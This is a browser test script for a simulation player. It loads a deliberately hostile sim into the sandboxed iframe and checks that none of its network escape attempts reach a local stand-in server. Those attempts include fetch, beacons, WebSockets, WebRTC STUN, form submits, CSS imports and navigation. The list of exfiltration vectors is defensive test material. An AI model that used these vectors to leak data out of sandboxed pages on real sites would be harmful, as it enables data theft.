#!/usr/bin/env node
/*
 * Does the sim sandbox hold in a real browser? (jsdom enforces neither the
 * sandbox attribute nor Content-Security-Policy, so the other tests can't tell.)
 *
 * Serves the repo on localhost, opens the real player with a sim that tries
 * to reach a second local server every way it can, and fails if a single request
 * arrives, in the preview or in Play. Then checks that ordinary catalog sims
 * still boot, with charts and without policy violations.
 *
 * Usage:   node sandbox_test.js                    # chromium
 *          node sandbox_test.js firefox            # or webkit
 *          node sandbox_test.js chromium --all     # boot the entire catalog (minutes)
 *
 * Requires: npm ci, and once per browser: npx playwright install <browser>
 */
const playwright = require('playwright');
const dgram = require('dgram');
const fs = require('fs');
const http = require('http');
const path = require('path');

const ROOT = path.join(__dirname, '..', '..');
const args = process.argv.slice(2);
const ALL = args.includes('--all');
const BROWSER = args.find((a) => !a.startsWith('--')) || 'chromium';
const HOST_SIM = '015';
const TYPES = {
  '.html': 'text/html', '.js': 'text/javascript', '.css': 'text/css', '.json': 'application/json',
  '.svg': 'image/svg+xml', '.webp': 'image/webp', '.png': 'image/png', '.md': 'text/markdown'
};

function listen(handler) {
  return new Promise((resolve) => {
    const s = http.createServer(handler).listen(0, '127.0.0.1', () => resolve(s));
  });
}
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

/* Every way out we know of. %O is the outside server, %U a UDP port standing in for a STUN server. */
const ESCAPES = {
  fetch: "fetch('%O/fetch',{mode:'no-cors'}).catch(function(){})",
  xhr: "var x=new XMLHttpRequest();x.open('GET','%O/xhr');x.send()",
  beacon: "navigator.sendBeacon('%O/beacon','x')",
  websocket: "new WebSocket('%O/websocket'.replace('http','ws'))",
  eventsource: "new EventSource('%O/eventsource')",
  image: "new Image().src='%O/image'",
  script: "var s=document.createElement('script');s.src='%O/script';document.head.appendChild(s)",
  stylesheet: "var l=document.createElement('link');l.rel='stylesheet';l.href='%O/stylesheet';document.head.appendChild(l)",
  'css import': "var c=document.createElement('style');c.textContent='@import url(%O/css-import);';document.head.appendChild(c)",
  'css background': "document.body.style.backgroundImage='url(%O/css-background)'",
  media: "new Audio('%O/media').load()",
  iframe: "var i=document.createElement('iframe');i.src='%O/iframe';document.body.appendChild(i)",
  form: "var f=document.createElement('form');f.action='%O/form';document.body.appendChild(f);f.submit()",
  popup: "window.open('%O/popup')",
  'top navigation': "window.top.location='%O/top-navigation'",
  webrtc: "var p=new RTCPeerConnection({iceServers:[{urls:'stun:127.0.0.1:%U'}]});p.createDataChannel('x');" +
    'p.createOffer().then(function(o){return p.setLocalDescription(o)}).catch(function(){})',
  // last: if it worked, the frame would be gone
  'self navigation': "setTimeout(function(){location.href='%O/self-navigation'},400)"
};

(async () => {
  const site = await listen((req, res) => {
    const rel = decodeURIComponent(req.url.split('?')[0]).replace(/\/$/, '/index.html');
    const file = path.join(ROOT, rel);
    if (!file.startsWith(ROOT + path.sep)) { res.writeHead(404); res.end(); return; }
    fs.readFile(file, (err, body) => {
      res.writeHead(err ? 404 : 200, { 'content-type': TYPES[path.extname(file)] || 'application/octet-stream' });
      res.end(err ? '' : body);
    });
  });
  const hits = [];
  const outside = await listen((req, res) => {
    hits.push(req.url);
    res.writeHead(200, { 'access-control-allow-origin': '*' });
    res.end();
  });
  outside.on('upgrade', (req, socket) => { hits.push(req.url); socket.destroy(); });
  const stun = dgram.createSocket('udp4');
  stun.on('message', () => { if (!hits.includes('/webrtc')) hits.push('/webrtc'); });
  await new Promise((r) => stun.bind(0, '127.0.0.1', r));

  const player = 'http://127.0.0.1:' + site.address().port + '/player/';
  const origin = 'http://127.0.0.1:' + outside.address().port;
  const failures = [];
  const report = (ok, label) => { console.log((ok ? '✔ ' : '✘ ') + label); if (!ok) failures.push(label); };

  const browser = await playwright[BROWSER].launch();

  /* 1. a hostile sim gets nothing out */
  const hostile = JSON.parse(fs.readFileSync(path.join(ROOT, 'jsons', HOST_SIM + '.json'), 'utf-8'));
  hostile.externalid = 'hostile';
  hostile.js += '\n;window.addEventListener("load",function(){window.__tried=[];' +
    Object.entries(ESCAPES).map(([name, code]) =>
      'try{' + code.replaceAll('%O', origin).replaceAll('%U', stun.address().port) + '}catch(e){}window.__tried.push(' + JSON.stringify(name) + ');'
    ).join('\n') + '});';
  const page = await browser.newPage();
  await page.goto(player);
  await page.waitForFunction(() => document.querySelectorAll('#viewCatalog img').length > 0);
  await page.setInputFiles('#filePick', { name: 'hostile.json', mimeType: 'application/json', buffer: Buffer.from(JSON.stringify(hostile)) });
  for (const [view, frameId] of [['preview', '#previewLive'], ['play', '#frame']]) {
    hits.length = 0;
    if (view === 'play') await page.click('#btnPlay');
    const frame = await (await page.waitForSelector(frameId)).contentFrame();
    // prove the attempts ran: a sim that never started would pass for the wrong reason
    const tried = await frame.waitForFunction(() => window.__tried && window.__tried.length, null, { timeout: 10000 })
      .then((h) => h.jsonValue()).catch(() => 0);
    await sleep(2000);
    const n = Object.keys(ESCAPES).length;
    report(tried === n, `${view}: the hostile sim ran and tried ${tried}/${n} ways out`);
    report(hits.length === 0, `${view}: nothing reached the outside server` + (hits.length ? ' — got ' + [...new Set(hits)].join(' ') : ''));
  }
  await page.close();

  /* 2. ordinary sims still work under the same policy */
  let ids = fs.readdirSync(path.join(ROOT, 'jsons')).filter((f) => f.endsWith('.json')).map((f) => f.slice(0, -5));
  if (!ALL) { const step = Math.floor(ids.length / 24); ids = ids.filter((_, i) => i % step === 0); }
  const bad = [];
  let next = 0;
  await Promise.all([0, 1, 2, 3].map(async () => {
    const p = await browser.newPage();
    let id;
    p.on('pageerror', (e) => bad.push(id + ': ' + e.message));
    p.on('console', (m) => { if (/content.security.policy/i.test(m.text())) bad.push(id + ': ' + m.text().slice(0, 160)); });
    while (next < ids.length) {
      id = ids[next++];
      try {
        await p.goto(player + '?sim=' + id);
        await p.click('#btnPlay');
        const frame = await (await p.$('#frame')).contentFrame();
        await frame.waitForFunction(() => window.mySimulation && window.Chart && document.getElementById('nextPeriodBtn'), null, { timeout: 15000 });
      } catch (e) { bad.push(id + ': did not start — ' + e.message.split('\n')[0]); }
    }
    await p.close();
  }));
  report(bad.length === 0, `${ids.length} catalog sims start with charts and no policy violations` + (bad.length ? '\n  ' + bad.slice(0, 20).join('\n  ') : ''));

  await browser.close();
  site.close(); outside.close(); stun.close();
  console.log(failures.length ? `\n${failures.length} failed (${BROWSER})` : `\nall passed (${BROWSER})`);
  process.exit(failures.length ? 1 : 0);
})().catch((e) => { console.error(e); process.exit(1); });
